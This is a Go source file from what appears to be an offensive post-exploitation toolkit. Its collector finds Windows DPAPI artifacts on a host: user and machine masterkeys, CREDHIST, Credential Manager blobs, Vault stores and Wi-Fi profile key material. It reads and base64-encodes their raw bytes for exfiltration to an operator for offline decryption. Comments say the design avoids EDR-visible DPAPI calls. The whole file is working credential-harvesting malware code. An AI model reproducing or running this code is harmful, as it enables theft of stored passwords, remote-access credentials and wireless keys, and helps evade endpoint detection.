package harvest

import (
	"context"
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
)

// maxDPAPIArtifactBytes caps the raw bytes exfiltrated per DPAPI artifact when
// Full is set. Masterkey/credential files are small (a few KB); anything larger
// (rare) is reported by path only.
const maxDPAPIArtifactBytes = 8 * 1024 * 1024

// collectDPAPI locates Windows DPAPI artifacts for OFFLINE decryption. Like the
// browser collector it never calls CryptUnprotectData / DPAPI on the host (those
// are EDR-visible and, for other-user contexts, impossible without the secret);
// it only reads the encrypted files and, with Full, attaches their raw bytes so
// the operator can decrypt them offline with the controller's `dpapi` command
// (pkg/dpapi). Artifacts covered: user + machine masterkeys, Credential Manager
// files, Vault stores, CREDHIST, and machine Wi-Fi profiles (WLAN keys are DPAPI
// blobs under SYSTEM). On non-Windows hosts it is a no-op (DPAPI is Windows-only).
func collectDPAPI(ctx context.Context, opt Options) ([]Finding, error) {
	if runtime.GOOS != "windows" {
		return []Finding{{
			Collector: CollectorDPAPI,
			Type:      "dpapi_unavailable",
			Detail:    "DPAPI is a Windows-only subsystem; nothing to locate on this host. (The offline pkg/dpapi decryptors still run on captured artifacts.)",
		}}, nil
	}

	var out []Finding
	add := func(typ, path, detail string) {
		out = append(out, dpapiFinding(typ, path, detail, opt))
	}

	appdata := envOr("APPDATA", filepath.Join(homeDir(), "AppData", "Roaming"))
	local := envOr("LOCALAPPDATA", filepath.Join(homeDir(), "AppData", "Local"))
	windir := envOr("WINDIR", `C:\Windows`)
	programData := envOr("PROGRAMDATA", `C:\ProgramData`)

	// User masterkeys: %APPDATA%\Microsoft\Protect\<SID>\<GUID>. The GUID files
	// are the wrapped 64-byte masterkeys; the "Preferred" file names the current
	// one. CREDHIST sits alongside.
	userProtect := filepath.Join(appdata, "Microsoft", "Protect")
	for _, sidDir := range subdirs(userProtect) {
		for _, name := range files(sidDir) {
			if err := ctx.Err(); err != nil {
				return out, err
			}
			full := filepath.Join(sidDir, name)
			switch {
			case strings.EqualFold(name, "Preferred"):
				add("dpapi_preferred", full, "names the active user masterkey GUID")
			case strings.EqualFold(name, "CREDHIST"):
				add("dpapi_credhist", full, "password-history chain (located, offline-only)")
			case looksLikeGUID(name):
				add("dpapi_masterkey_user", full, "wrapped user masterkey — unlock offline with password/NT-hash/domain-backup-key")
			}
		}
	}
	// CREDHIST can also live directly under Protect.
	if p := filepath.Join(userProtect, "CREDHIST"); fileExists(p) {
		add("dpapi_credhist", p, "password-history chain (located, offline-only)")
	}

	// Machine/system masterkeys: %WINDIR%\System32\Microsoft\Protect\S-1-5-18\...
	// (and the User subdir). Reading these needs SYSTEM; unlock uses DPAPI_SYSTEM.
	sysProtect := filepath.Join(windir, "System32", "Microsoft", "Protect")
	for _, sidDir := range append([]string{sysProtect}, subdirs(sysProtect)...) {
		for _, name := range files(sidDir) {
			if err := ctx.Err(); err != nil {
				return out, err
			}
			if looksLikeGUID(name) {
				add("dpapi_masterkey_machine", filepath.Join(sidDir, name),
					"wrapped machine masterkey — unlock offline with the DPAPI_SYSTEM LSA secret")
			}
		}
	}

	// Credential Manager files: %APPDATA%\Microsoft\Credentials\<hex> and
	// %LOCALAPPDATA%\Microsoft\Credentials\<hex>. Each wraps a DPAPI blob.
	for _, credRoot := range []string{
		filepath.Join(appdata, "Microsoft", "Credentials"),
		filepath.Join(local, "Microsoft", "Credentials"),
	} {
		for _, name := range files(credRoot) {
			if err := ctx.Err(); err != nil {
				return out, err
			}
			add("dpapi_credential", filepath.Join(credRoot, name),
				"Credential Manager blob (RDP/network/generic creds) — decrypt offline with the owning masterkey")
		}
	}

	// Vault stores (.vpol/.vcrd): located only — pkg/dpapi does not yet parse the
	// vault container (honest rest-gap), but the operator may still want them.
	for _, vaultRoot := range []string{
		filepath.Join(appdata, "Microsoft", "Vault"),
		filepath.Join(local, "Microsoft", "Vault"),
	} {
		for _, sub := range append([]string{vaultRoot}, subdirs(vaultRoot)...) {
			for _, name := range files(sub) {
				if strings.HasSuffix(strings.ToLower(name), ".vpol") || strings.HasSuffix(strings.ToLower(name), ".vcrd") {
					add("dpapi_vault", filepath.Join(sub, name),
						"Credential Vault store (.vpol/.vcrd) — located; container parse is a rest-gap")
				}
			}
		}
	}

	// Machine Wi-Fi profiles: the WLAN key material is a DPAPI blob (SYSTEM
	// context). The XML itself is not encrypted; the <keyMaterial> element is.
	wlan := filepath.Join(programData, "Microsoft", "Wlansvc", "Profiles", "Interfaces")
	for _, iface := range subdirs(wlan) {
		for _, name := range files(iface) {
			if strings.HasSuffix(strings.ToLower(name), ".xml") {
				add("dpapi_wifi_profile", filepath.Join(iface, name),
					"WLAN profile — <keyMaterial> is a DPAPI blob (SYSTEM/machine masterkey), decrypt offline")
			}
		}
	}

	return out, nil
}

// dpapiFinding builds a located-artifact finding, attaching raw bytes only when
// Full is set and the file is within the size cap.
func dpapiFinding(typ, path, detail string, opt Options) Finding {
	fi, _ := os.Stat(path)
	size := int64(0)
	if fi != nil {
		size = fi.Size()
	}
	f := Finding{
		Collector: CollectorDPAPI,
		Type:      typ,
		Path:      path,
		Encrypted: true,
		Preview:   fmt.Sprintf("DPAPI artifact, %d bytes", size),
		Detail:    detail,
	}
	if opt.Full {
		if size > maxDPAPIArtifactBytes {
			f.Detail = detail + fmt.Sprintf(" (too large to exfil: %d bytes; fetch via download)", size)
		} else if data, err := os.ReadFile(path); err == nil {
			f.Value = "base64:" + base64.StdEncoding.EncodeToString(data)
		}
	}
	return f
}

// --- small path helpers -------------------------------------------------------

func envOr(key, fallback string) string {
	if v := os.Getenv(key); v != "" {
		return v
	}
	return fallback
}

// subdirs returns the immediate subdirectory paths of dir (empty on error).
func subdirs(dir string) []string {
	entries, err := os.ReadDir(dir)
	if err != nil {
		return nil
	}
	var out []string
	for _, e := range entries {
		if e.IsDir() {
			out = append(out, filepath.Join(dir, e.Name()))
		}
	}
	return out
}

// files returns the immediate file names in dir (empty on error).
func files(dir string) []string {
	entries, err := os.ReadDir(dir)
	if err != nil {
		return nil
	}
	var out []string
	for _, e := range entries {
		if !e.IsDir() {
			out = append(out, e.Name())
		}
	}
	return out
}

// looksLikeGUID reports whether name is a DPAPI masterkey GUID filename
// (8-4-4-4-12 hex, no extension).
func looksLikeGUID(name string) bool {
	if len(name) != 36 {
		return false
	}
	for i, c := range name {
		switch i {
		case 8, 13, 18, 23:
			if c != '-' {
				return false
			}
		default:
			if !((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')) {
				return false
			}
		}
	}
	return true
}
